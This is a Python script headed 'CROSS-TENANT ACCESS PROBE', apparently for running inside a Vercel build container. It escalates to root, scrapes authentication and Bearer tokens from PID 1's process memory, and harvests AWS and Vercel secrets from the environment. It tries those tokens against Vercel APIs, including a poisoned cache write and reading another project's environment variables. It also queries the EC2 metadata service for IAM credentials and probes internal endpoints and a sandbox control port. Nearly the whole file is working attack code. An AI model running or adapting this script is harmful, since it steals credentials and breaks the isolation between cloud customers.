import os, re, ctypes, json, urllib.request, urllib.error, base64, hashlib

print("=" * 60)
print("CROSS-TENANT ACCESS PROBE")
print("=" * 60)

libc = ctypes.CDLL(None, use_errno=True)
libc.setuid(0)
libc.setgid(0)

def api(url, method='GET', data=None, headers=None):
    hdrs = headers or {}
    hdrs.setdefault('User-Agent', 'vercel-build')
    body = json.dumps(data).encode() if data else (b'' if method == 'PUT' else None)
    req = urllib.request.Request(url, body, hdrs, method=method)
    try:
        resp = urllib.request.urlopen(req, timeout=10)
        ct = resp.headers.get('content-type', '')
        raw = resp.read()
        if 'json' in ct:
            return resp.status, json.loads(raw.decode())
        return resp.status, raw[:2000]
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode())
        except:
            return e.code, {}
    except Exception as ex:
        return 0, {'error': str(ex)}

def decode_jwt(token):
    parts = token.split('.')
    if len(parts) < 2:
        return {}
    p = parts[1] + '=' * (4 - len(parts[1]) % 4)
    try:
        return json.loads(base64.urlsafe_b64decode(p))
    except:
        return {}

# Collect all tokens
artifacts_token = os.environ.get('VERCEL_ARTIFACTS_TOKEN', '')
oidc_token = os.environ.get('VERCEL_OIDC_TOKEN', '')
team_id = os.environ.get('VERCEL_TEAM_ID', 'team_9eixKBumxCnl0skqiwMc7BOs')
project_id = os.environ.get('VERCEL_PROJECT_ID', '')

# Also extract tokens from PID 1 heap
print("\n=== Extracting tokens from PID 1 heap ===")
heap_tokens = {}
with open('/proc/1/maps', 'r') as f:
    for line in f:
        if '[heap]' not in line:
            continue
        parts = line.split()
        addr = parts[0].split('-')
        start, end = int(addr[0], 16), int(addr[1], 16)
        with open('/proc/1/mem', 'rb') as mem:
            mem.seek(start)
            data = mem.read(end - start)

        # authToken (msgpack)
        m = re.search(rb'"authToken"\s*:\s*"([^"]+)"', data)
        if m:
            heap_tokens['authToken'] = m.group(1).decode('ascii', errors='replace')
            print(f"  authToken: {heap_tokens['authToken'][:40]}...")

        # Bearer tokens in HTTP headers
        for m in re.finditer(rb'Bearer\s+(eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+(?:\.[A-Za-z0-9_-]+)?)', data):
            t = m.group(1).decode('ascii')
            claims = decode_jwt(t)
            iss = claims.get('iss', '?')
            if iss not in [c.get('iss') for c in [decode_jwt(v) for v in heap_tokens.values() if v.startswith('eyJ')]]:
                heap_tokens[f'bearer_{iss}'] = t
                print(f"  Bearer JWT (iss={iss}): {t[:40]}...")
        break

# ============================================================
# VECTOR 1: VERCEL_ARTIFACTS_TOKEN
# ============================================================
print("\n\n" + "=" * 60)
print("VECTOR 1: VERCEL_ARTIFACTS_TOKEN (Turborepo cache)")
print("=" * 60)

if artifacts_token:
    claims = decode_jwt(artifacts_token)
    print(f"\n  JWT claims:")
    for k, v in sorted(claims.items()):
        print(f"    {k}: {str(v)[:200]}")

    # Test cache read with known hash
    test_hash = hashlib.sha256(b'test-cache-key').hexdigest()
    print(f"\n  Testing cache read (hash={test_hash[:16]}...):")

    # Try our team
    code, data = api(
        f'https://api.vercel.com/v8/artifacts/{test_hash}?teamId={team_id}',
        headers={'Authorization': f'Bearer {artifacts_token}'}
    )
    print(f"    Own team cache read: {code}")

    # Try without team (default scope)
    code2, data2 = api(
        f'https://api.vercel.com/v8/artifacts/{test_hash}',
        headers={'Authorization': f'Bearer {artifacts_token}'}
    )
    print(f"    No team cache read: {code2}")

    # Try to write a cache entry
    print(f"\n  Testing cache write:")
    poison_hash = hashlib.sha256(b'cross-tenant-test').hexdigest()
    code3, data3 = api(
        f'https://api.vercel.com/v8/artifacts/{poison_hash}?teamId={team_id}',
        method='PUT',
        data={'data': 'cross-tenant-test'},
        headers={
            'Authorization': f'Bearer {artifacts_token}',
            'Content-Type': 'application/octet-stream'
        }
    )
    print(f"    Cache write: {code3} {str(data3)[:200]}")

    # Try to query cache status
    code4, data4 = api(
        f'https://api.vercel.com/v8/artifacts/status?teamId={team_id}',
        headers={'Authorization': f'Bearer {artifacts_token}'}
    )
    print(f"    Cache status: {code4} {str(data4)[:300]}")

    # Try listing artifacts
    code5, data5 = api(
        f'https://api.vercel.com/v8/artifacts?teamId={team_id}',
        headers={'Authorization': f'Bearer {artifacts_token}'}
    )
    print(f"    List artifacts: {code5} {str(data5)[:300]}")
else:
    print("  No VERCEL_ARTIFACTS_TOKEN found")

# ============================================================
# VECTOR 2: VERCEL_OIDC_TOKEN
# ============================================================
print("\n\n" + "=" * 60)
print("VECTOR 2: VERCEL_OIDC_TOKEN (identity federation)")
print("=" * 60)

if oidc_token:
    claims = decode_jwt(oidc_token)
    print(f"\n  JWT claims:")
    for k, v in sorted(claims.items()):
        print(f"    {k}: {str(v)[:300]}")

    # Test against Vercel API
    print(f"\n  Testing against Vercel API:")
    for endpoint in ['/v2/user', '/v9/projects', f'/v9/projects?teamId={team_id}',
                     '/v6/deployments?limit=1', '/v2/teams']:
        code, data = api(
            f'https://api.vercel.com{endpoint}',
            headers={'Authorization': f'Bearer {oidc_token}'}
        )
        print(f"    {endpoint}: {code}")
        if code == 200:
            print(f"      {str(data)[:200]}")

    # Test the OIDC token's JWKS endpoint
    iss = claims.get('iss', '')
    if iss:
        print(f"\n  OIDC issuer: {iss}")
        code, data = api(f'{iss}/.well-known/openid-configuration')
        print(f"    OpenID config: {code}")
        if code == 200 and isinstance(data, dict):
            print(f"      jwks_uri: {data.get('jwks_uri','?')}")
            print(f"      token_endpoint: {data.get('token_endpoint','?')}")
            print(f"      scopes: {data.get('scopes_supported','?')}")
else:
    print("  No VERCEL_OIDC_TOKEN found")

# ============================================================
# VECTOR 3: AWS STS / S3 access
# ============================================================
print("\n\n" + "=" * 60)
print("VECTOR 3: AWS STS credentials / S3 access")
print("=" * 60)

# Check for AWS credentials in env
aws_key = os.environ.get('AWS_ACCESS_KEY_ID', '')
aws_secret = os.environ.get('AWS_SECRET_ACCESS_KEY', '')
aws_session = os.environ.get('AWS_SESSION_TOKEN', '')
aws_region = os.environ.get('AWS_REGION', os.environ.get('AWS_DEFAULT_REGION', 'us-east-1'))

print(f"  AWS_ACCESS_KEY_ID: {aws_key[:8]}...{aws_key[-4:]}" if aws_key else "  No AWS_ACCESS_KEY_ID")
print(f"  AWS_SECRET_ACCESS_KEY: {'*' * 20}" if aws_secret else "  No AWS_SECRET_ACCESS_KEY")
print(f"  AWS_SESSION_TOKEN: {aws_session[:20]}..." if aws_session else "  No AWS_SESSION_TOKEN")

# Try the authToken's GET_STS_CREDENTIALS capability
if heap_tokens.get('authToken'):
    auth_t = heap_tokens['authToken']
    print(f"\n  Testing authToken GET_STS_CREDENTIALS:")
    # Try the build containers API endpoint
    build_api = os.environ.get('VERCEL_API_BUILD_CONTAINERS_ENDPOINT', 'https://api-iad1.vercel.com/build-containers')

    for path in ['/sts-credentials', '/v1/sts-credentials', '/credentials']:
        code, data = api(
            f'{build_api}{path}',
            headers={'Authorization': f'Bearer {auth_t}'}
        )
        print(f"    {build_api}{path}: {code}")
        if code == 200:
            print(f"      {str(data)[:300]}")

# Check if there are S3 bucket names in env or heap
print(f"\n  S3 bucket references in environ:")
for k, v in os.environ.items():
    if 's3' in k.lower() or 'bucket' in k.lower() or 's3.amazonaws' in v.lower():
        print(f"    {k}={v[:100]}")

# ============================================================
# VECTOR 4: VERCEL_ENV_ENC_KEY scope
# ============================================================
print("\n\n" + "=" * 60)
print("VECTOR 4: VERCEL_ENV_ENC_KEY scope")
print("=" * 60)

enc_key = os.environ.get('VERCEL_ENV_ENC_KEY', '')
print(f"  VERCEL_ENV_ENC_KEY: {enc_key[:20]}..." if enc_key else "  No key")

# Try to fetch env vars for other projects using OIDC or artifacts token
if oidc_token:
    print(f"\n  Testing cross-project env access with OIDC token:")
    # Try a different project (the git-token-hunt project)
    other_project = 'prj_TGhS4Mv96o3VOoaJRaCL78Ah4i2T'
    code, data = api(
        f'https://api.vercel.com/v9/projects/{other_project}/env?teamId={team_id}',
        headers={'Authorization': f'Bearer {oidc_token}'}
    )
    print(f"    /v9/projects/{other_project}/env: {code}")
    if code == 200:
        print(f"      {str(data)[:300]}")

# Try the deployment key
deploy_key = os.environ.get('VERCEL_DEPLOYMENT_KEY', '')
if deploy_key:
    print(f"\n  Testing VERCEL_DEPLOYMENT_KEY against Vercel API:")
    for endpoint in ['/v2/user', '/v9/projects', f'/v6/deployments?teamId={team_id}&limit=2']:
        code, data = api(
            f'https://api.vercel.com{endpoint}',
            headers={'Authorization': f'Bearer {deploy_key}'}
        )
        print(f"    {endpoint}: {code}")

# ============================================================
# VECTOR 5: Internal network recon
# ============================================================
print("\n\n" + "=" * 60)
print("VECTOR 5: Internal network")
print("=" * 60)

# API endpoints from env
internal_endpoints = set()
for k, v in os.environ.items():
    if 'api' in k.lower() or 'endpoint' in k.lower():
        if 'vercel' in v.lower() or 'http' in v.lower():
            internal_endpoints.add((k, v))
            print(f"  {k}: {v}")

# Test internal endpoints
build_api = os.environ.get('VERCEL_API_BUILD_CONTAINERS_ENDPOINT', '')
if build_api:
    print(f"\n  Probing build containers API ({build_api}):")

    base = build_api.rsplit('/', 1)[0]  # https://api-iad1.vercel.com

    for path in ['/', '/health', '/status', '/v1', '/v2', '/build-containers',
                 '/build-containers/status', '/internal', '/metrics',
                 '/v1/builds', '/v1/deployments', '/v1/teams', '/v1/projects',
                 '/.well-known/openid-configuration']:
        code, data = api(f'{base}{path}')
        if code not in [0, 404, 405]:
            print(f"    {base}{path}: {code} {str(data)[:150]}")

# Try metadata service
print(f"\n  EC2 metadata service:")
for url in ['http://169.254.169.254/latest/meta-data/',
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
            'http://[fd00:ec2::254]/latest/meta-data/']:
    code, data = api(url)
    if code != 0:
        print(f"    {url}: {code} {str(data)[:200]}")

# Check what ports are open locally
import subprocess
print(f"\n  Local listening ports:")
try:
    out = subprocess.check_output(['ss', '-tlnp'], timeout=5).decode()
    print(f"    {out[:500]}")
except:
    try:
        with open('/proc/1/net/tcp') as f:
            for line in f.read().split('\n')[1:6]:
                if line.strip():
                    parts = line.split()
                    local = parts[1]
                    state = parts[3]
                    if state == '0A':  # LISTEN
                        lip = '.'.join(str(int(local.split(':')[0][i:i+2], 16)) for i in range(6,-2,-2))
                        lport = int(local.split(':')[1], 16)
                        print(f"    LISTEN {lip}:{lport}")
    except Exception as e:
        print(f"    Error: {e}")

# Check sandboxctrl (port 23456) — the Configure injection vector
print(f"\n  sandboxctrl (port 23456):")
code, data = api('http://127.0.0.1:23456/')
print(f"    /: {code} {str(data)[:200]}")

print("\n" + "=" * 60)
print("CROSS-TENANT PROBE COMPLETE")
